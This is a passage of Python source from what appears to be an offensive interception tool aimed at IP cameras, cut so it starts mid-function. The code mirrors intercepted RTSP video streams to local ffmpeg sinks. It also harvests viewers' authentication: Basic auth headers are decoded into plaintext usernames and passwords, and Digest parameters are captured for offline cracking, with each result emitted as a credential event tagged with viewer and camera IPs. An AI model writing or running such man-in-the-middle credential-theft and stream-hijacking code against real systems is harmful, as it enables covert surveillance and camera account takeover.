                    return line.split(" ", 1)[1].strip()
        return track.media or "unknown"

    def _warn_midstream(self, client_ip: str, camera_ip: str, transport: str) -> None:
        key = (client_ip, camera_ip, transport)
        if key in self._midstream_warned:
            return
        self._midstream_warned.add(key)
        self._emit({
            "type": "warning",
            "message": (
                "Observed RTSP media between {client} and {camera}, but the session "
                "handshake/SDP was not captured (the stream started before interception)"
            ).format(client=client_ip, camera=camera_ip),
            "midstream": True,
            "client_ip": client_ip,
            "camera_ip": camera_ip,
            "transport": transport,
        })

    def _mirror_track_index(self, session: RtspSession) -> int | None:
        if session.mirror_track_index is not None:
            return session.mirror_track_index
        for track in session.tracks:
            if track.media == "video" and track.transport is not None:
                return track.index
        for track in session.tracks:
            if track.media == "video":
                return track.index
        return session.tracks[0].index if session.tracks else None

    def _ensure_mirror(
        self,
        session: RtspSession,
        active_track: MediaTrack | None = None,
    ) -> bool:
        if session.sdp_path is not None:
            return True
        if not session.sdp or not session.tracks:
            return False

        selected_index = (
            active_track.index
            if active_track is not None
            else self._mirror_track_index(session)
        )
        path = self._create_sink(session, "mirror", track_index=selected_index)
        if path is None:
            return False
        session.mirror_track_index = selected_index
        session.sdp_path = path
        primary_sink = session.sinks[0]
        for track in session.tracks:
            if (
                track.index < len(primary_sink.ports)
                and primary_sink.ports[track.index] > 0
            ):
                track.local_port = primary_sink.ports[track.index]
        return True

    def create_consumer_source(
        self,
        session_key: tuple[str, str, int],
        label: str = "consumer",
    ) -> str | None:
        """
        Allocate an independent local SDP/port sink for one more ffmpeg consumer.
        """
        with self._lock:
            session = self._sessions.get(tuple(session_key))
            if session is None or not session.sdp or not session.tracks:
                return None
            return self._create_sink(
                session,
                label,
                track_index=self._mirror_track_index(session),
            )

    def _create_sink(
        self,
        session: RtspSession,
        label: str,
        *,
        track_index: int | None = None,
    ) -> str | None:
        local_ports: list[int] = []
        sender: socket.socket | None = None
        probes: list[socket.socket] = []
        try:
            # Bind the sender first so the free local ports chosen for ffmpeg
            # can never collide with the sender's own source port.
            sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sender.bind(("127.0.0.1", 0))

            for track in session.tracks:
                if track_index is not None and track.index != track_index:
                    local_ports.append(0)
                    continue
                # Keep each probe socket bound until every port has been
                # chosen, otherwise the OS may hand out the same ephemeral
                # port twice for multi-track SDPs.
                probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                probe.bind(("127.0.0.1", 0))
                probes.append(probe)
                local_ports.append(int(probe.getsockname()[1]))
            for probe in probes:
                probe.close()
            probes.clear()

            include = (
                {track_index}
                if track_index is not None
                else None
            )
            local_sdp = build_local_sdp(session.sdp, local_ports, include)
            safe_label = "".join(
                character if character.isalnum() or character in "-_" else "_"
                for character in label
            ) or "consumer"
            fd, path = tempfile.mkstemp(
                prefix=f"pwneye-interception-{safe_label}-",
                suffix=".sdp",
            )
            os.close(fd)
            Path(path).write_text(local_sdp, encoding="utf-8")
            session.sinks.append(MirrorSink(path=path, ports=local_ports, sender=sender))
            return path
        except OSError:
            for probe in probes:
                try:
                    probe.close()
                except OSError:
                    pass
            if sender is not None:
                try:
                    sender.close()
                except OSError:
                    pass
            return None

    def _handle_authorization(
        self,
        *,
        authorization: str,
        method: str,
        url: str,
        stream_url: str,
        headers: dict[str, str],
        client_ip: str,
    ) -> None:
        event_url = stream_url or url
        scheme, params = _parse_www_authenticate(authorization)
        if scheme == "basic":
            token = authorization.split(None, 1)[1].strip() if " " in authorization else ""
            if not token:
                return
            try:
                padded = token + "=" * (-len(token) % 4)
                decoded = base64.b64decode(padded).decode("utf-8", errors="ignore")
            except Exception:
                return
            username, separator, password = decoded.partition(":")
            if not separator:
                password = ""
            key = (username, password, event_url)
            if key in self._basic_seen:
                return
            self._basic_seen.add(key)
            self._emit({
                "type": "credentials",
                "source": "basic",
                "username": username,
                "password": password,
                "url": event_url,
                "viewer_ip": client_ip,
                "camera_ip": self.camera_ip,
                "port": self._port_from_url(event_url),
                "raw": authorization,
            })
            return

        if scheme != "digest":
            return

        username = params.get("username", "")
        realm = params.get("realm", "")
        nonce = params.get("nonce", "")
        response = params.get("response", "")
        uri = params.get("uri", "")
        qop = params.get("qop")
        nc = params.get("nc")
        cnonce = params.get("cnonce")
        algorithm = params.get("algorithm", "MD5") or "MD5"

        if not username or not realm or not nonce or not response:
            return

        key = (username, realm, nonce, response, uri, method)
        if key in self._digest_seen:
            return
        self._digest_seen.add(key)

        self._emit({
            "type": "digest_captured",
            "username": username,
            "realm": realm,
            "nonce": nonce,
            "method": method,
            "uri": uri or url,
            "response": response,
            "qop": qop,
            "nc": nc,
            "cnonce": cnonce,
            "algorithm": algorithm,
            "url": event_url,
            "viewer_ip": client_ip,
            "camera_ip": self.camera_ip,
            "port": self._port_from_url(event_url),
            "raw": authorization,
        })

    @staticmethod
    def _port_from_url(url: str) -> int:
        try:
            parsed = urlparse(url)
            return int(parsed.port or 554)
        except ValueError:
            return 554
